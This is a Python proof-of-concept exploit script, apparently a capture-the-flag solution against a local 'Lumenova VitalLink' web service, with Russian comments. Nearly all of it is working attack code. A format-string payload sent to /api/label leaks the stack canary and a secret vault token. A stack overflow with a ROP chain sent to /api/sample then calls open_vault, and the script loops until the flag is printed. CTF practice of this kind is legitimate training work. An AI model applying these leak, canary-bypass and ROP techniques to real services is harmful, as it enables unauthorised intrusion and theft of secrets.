#!/usr/bin/env python3
"""
Lumenova VitalLink — web PoC (random vault token)

1) label: leak canary (%51$p) + token (%20$s @ g_vault_token)
2) sample: overflow + ROP → open_vault(token)
"""
import re
import requests
from pwn import *

BASE = "http://127.0.0.1:8080"

pop_rdi    = 0x10027c0
ret        = 0x10027c1
open_vault = 0x1002a50
token_addr = 0x1005b40

BAD = {0x0A, 0x20, 0x7C}


def has_bad(x: int) -> bool:
    return any(b in BAD for b in p64(x))


def build_leak_label() -> bytes:
    # label[] @ format-arg #18 → кладём адрес в слот #20 → %20$s
    # "%51$p.%20$s\x00" = 12 байт; до оффсета 16 нужно 4 байта пада
    leak  = b"%51$p.%20$s\x00"
    leak += b"A" * (16 - len(leak))
    leak += p64(token_addr)
    return leak


while True:
    s = requests.Session()

    # 1. session
    r = s.post(f"{BASE}/api/session", timeout=15)
    r.raise_for_status()
    session_id = r.json()["session"]
    print(f"Session: {session_id}")

    # 2. label — leak canary + token (байты через latin-1)
    leak = build_leak_label()
    r = s.post(
        f"{BASE}/api/label",
        json={"session": session_id, "label": leak.decode("latin-1")},
        timeout=15,
    )
    r.raise_for_status()
    output = r.json()["output"]
    print(f"Output: {output!r}")

    m = re.search(r"patient=(0x[0-9a-fA-F]+)\.(.*)", output, re.S)
    if not m:
        print("[-] failed to parse leak, retry")
        continue

    canary = int(m.group(1), 16)
    raw_tok = m.group(2).split("\n", 1)[0].encode("latin-1", errors="surrogateescape")
    # %s режет leak на NUL внутри токена
    if len(raw_tok) < 8:
        print(f"[-] truncated token leak ({len(raw_tok)} bytes) — retry")
        continue
    token = u64(raw_tok[:8])

    print(f"Canary: {hex(canary)}")
    print(f"Token:  {hex(token)}")

    if has_bad(canary) or has_bad(token):
        print("[-] badchars in canary/token — new session")
        continue

    # после open_vault return → мусорный RIP → часто SIGSEGV;
    # портал успевает прочитать флаг не всегда → крутим до DataCity{
    payload  = b"A" * 264
    payload += p64(canary)
    payload += p64(0)
    payload += p64(pop_rdi)
    payload += p64(token)
    payload += p64(ret)
    payload += p64(open_vault)

    r = s.post(
        f"{BASE}/api/sample",
        json={"session": session_id, "sample": payload.hex()},
        timeout=15,
    )
    try:
        body = r.json()
        result = body.get("output") or body.get("error") or ""
    except Exception:
        result = r.text
    print(f"Result:\n{result}")

    if "DataCity{" in result and "n0t_th3_r34l" not in result:
        break
    print("[-] no full flag (truncation after vault) — retry")
